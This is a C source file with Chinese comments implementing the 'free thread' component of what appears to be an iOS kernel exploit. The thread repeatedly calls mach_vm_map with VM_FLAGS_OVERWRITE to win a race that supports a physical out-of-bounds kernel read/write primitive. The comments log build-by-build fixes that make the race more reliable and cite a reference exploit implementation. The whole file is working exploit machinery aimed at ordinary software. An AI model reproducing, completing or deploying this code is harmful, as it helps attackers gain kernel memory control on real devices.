#include "free_thread.h"

#include <pthread.h>
#include <sched.h>
#include <stdio.h>
#include <time.h>

/*
 * BUILD 52 —— free 线程从「一失败就自杀」改成「常驻服务线程」。
 *
 * BUILD 51 及之前：
 *   连续 3 次 mach_vm_map 失败 -> 置 shared->give_up = 1 并 break 退出。
 *   而 give_up 在 phys_oob.c 的两个原语入口是【无日志、无复位】的短路：
 *       if (give_up) return KERN_FAILURE;
 *   于是：
 *     - 卡点 A 的日志里 physical_oob_write_mo 返回失败，却没有任何
 *       "physical_oob_write_mo: ..." 的 LOG_ERR（它的四个失败分支有三个会打日志），
 *       唯一解释就是入口短路；
 *     - 入口短路只有两个条件：!KRW_ALIVE() 与 give_up。OOB 阶段没有任何
 *       KRW_FAIL() 调用点，g_krw_dead 必然是 0，所以只能是 give_up = 1；
 *     - free 线程 break 之后没人再清 race_sync，主线程下一次读会在 20000 次
 *       自旋后超时，然后再次置 give_up —— 这条链路一旦断就永久断。
 *
 * BUILD 52 的语义：
 *   map 失败是【瞬时状态】（VA 被主线程抢占、memory object 已 deallocate、
 *   target_object 还没写入），不该判死整个 OOB 通道。失败就清 race_sync
 *   继续等下一轮；give_up 只当「本轮跳过」用，线程永远不退出。
 *   正常结束只认 go_sync = 0（pe() 末尾会置 0 并 pthread_join）。
 */

/* 空闲提醒间隔（毫秒）：只提醒，不退出 */
#define FREE_THREAD_IDLE_WARN_MS 30000

static int64_t ds_now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (int64_t)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

void* free_thread_worker(void* arg) {
    free_thread_shared_t* shared = arg;

    /*
     * BUILD 52：启动等待加 5 秒超时。
     * 原来这里是 `while (free_thread_start == 0) sched_yield();` ——
     * 如果 initialize_physical_read_write() 失败（PurpleGfxMem 分配不到，
     * 游戏占 3GB+ 时确实会发生），free_thread_start 永远不会被置 1，
     * 而 pe() 的失败分支会执行 `pthread_join` → 主线程永久挂住。
     */
    {
        int64_t boot_wait = ds_now_ms();
        while (atomic_load_explicit(&shared->free_thread_start, memory_order_seq_cst) == 0) {
            if (ds_now_ms() - boot_wait > 5000) {
                LOG_ERR("free_thread: 等 free_thread_start 超时 5s，线程自退（initialize 可能失败）");
                atomic_store_explicit(&shared->race_sync, 0, memory_order_seq_cst);
                atomic_store_explicit(&shared->free_ready, 0, memory_order_release);
                return NULL;
            }
            sched_yield();
        }
    }

    mach_vm_address_t free_target = atomic_load_explicit(&shared->free_target_sync, memory_order_seq_cst);
    mach_vm_size_t free_target_size = atomic_load_explicit(&shared->free_target_size_sync, memory_order_seq_cst);

    while (atomic_load_explicit(&shared->go_sync, memory_order_seq_cst) == 0) {
        /* 理论上 initialize_physical_read_write() 里 free_thread_start 与 go_sync
         * 是连续写的，窗口极小；这里只是避免 initialize 失败时烧满一个核。 */
        struct timespec nap = {0, 200 * 1000};   /* 0.2ms */
        nanosleep(&nap, NULL);
    }

    uint64_t total_fails = 0;
    int64_t idle_since = ds_now_ms();
    bool idle_warned = false;

    atomic_store_explicit(&shared->free_ready, 1, memory_order_release);
    LOG_K("free_thread: 进入主循环（常驻模式）target=0x%llx size=0x%llx",
          (unsigned long long)free_target, (unsigned long long)free_target_size);

    while (atomic_load_explicit(&shared->go_sync, memory_order_seq_cst) != 0) {
        /*
         * BUILD 52：收到 give_up 不再退出。
         * 只把 race_sync 放开、让出 CPU，等主线程 reset gate 后继续服务。
         * 否则 give_up 一旦置位，线程死了，reset 也没人接活。
         */
        if (atomic_load_explicit(&shared->give_up, memory_order_acquire)) {
            atomic_store_explicit(&shared->race_sync, 0, memory_order_seq_cst);
            struct timespec nap = {0, 1000 * 1000};   /* 1ms */
            nanosleep(&nap, NULL);
            continue;
        }

        /* 等待主线程发起一轮竞态；不再因空闲退出（正常结束靠 go_sync = 0） */
        while (atomic_load_explicit(&shared->race_sync, memory_order_seq_cst) == 0) {
            if (atomic_load_explicit(&shared->go_sync, memory_order_seq_cst) == 0) {
                goto out;
            }
            if (ds_now_ms() - idle_since > FREE_THREAD_IDLE_WARN_MS) {
                if (!idle_warned) {
                    LOG_K("free_thread: 已空闲 >%d ms，线程保持存活等待 race",
                          FREE_THREAD_IDLE_WARN_MS);
                    idle_warned = true;
                }
                idle_since = ds_now_ms();
            }
            sched_yield();
        }
        idle_since = ds_now_ms();
        idle_warned = false;

        mach_port_t target_object = (mach_port_t)atomic_load_explicit(&shared->target_object_sync, memory_order_seq_cst);
        mach_vm_offset_t target_object_offset = atomic_load_explicit(&shared->target_object_offset_sync, memory_order_seq_cst);

        /*
         * BUILD 52：补上参考实现（opa334/darksword.m free_thread）里的空对象守卫。
         * 主线程在两次原语之间会把 target_object_sync 清零（phys_oob.c 的正常返回路径），
         * 此时若 race_sync 被置 1，BUILD 51 会拿 MACH_PORT_NULL 去 mach_vm_map，
         * 稳定失败 3 次 -> 直接判死整条通道。
         */
        if (target_object == MACH_PORT_NULL || free_target == 0 || free_target_size == 0) {
            atomic_store_explicit(&shared->race_sync, 0, memory_order_seq_cst);
            continue;
        }

        mach_vm_address_t target_addr = free_target;
        kern_return_t kr = mach_vm_map(mach_task_self(), &target_addr, free_target_size, 0,
                                       VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, target_object,
                                       target_object_offset, false, VM_PROT_DEFAULT,
                                       VM_PROT_DEFAULT, VM_INHERIT_NONE);

        atomic_store_explicit(&shared->last_kr, (uint64_t)kr, memory_order_seq_cst);

        if (kr != KERN_SUCCESS) {
            total_fails++;
            atomic_fetch_add_explicit(&shared->fail_count, 1, memory_order_seq_cst);
            /*
             * BUILD 52：竞态窗口内只允许打第一行。
             * BUILD 41 的教训是「写原语每步落盘 → 时序被拖垮」，free 线程同理：
             * 它在两次 map 之间，多一次 fprintf(stderr) 就可能把竞态窗口错过。
             * 后续失败只累加到 shared->fail_count，由主线程在 gate reset 时汇总打印。
             */
            if (total_fails == 1) {
                LOG_K("free_thread: 第 1 次 map 失败 kr=%d (%s) off=0x%llx（继续服务，不放弃；后续静默计数）",
                      kr, mach_error_string(kr), (unsigned long long)target_object_offset);
            }

            /* 放开 race_sync，让主线程不必等我们 */
            atomic_store_explicit(&shared->race_sync, 0, memory_order_seq_cst);
            continue;
        }

        atomic_store_explicit(&shared->race_sync, 0, memory_order_seq_cst);
    }

out:
    atomic_store_explicit(&shared->free_ready, 0, memory_order_release);
    /* 保证 race_sync 不会把主线程卡住 */
    atomic_store_explicit(&shared->race_sync, 0, memory_order_seq_cst);
    return NULL;
}
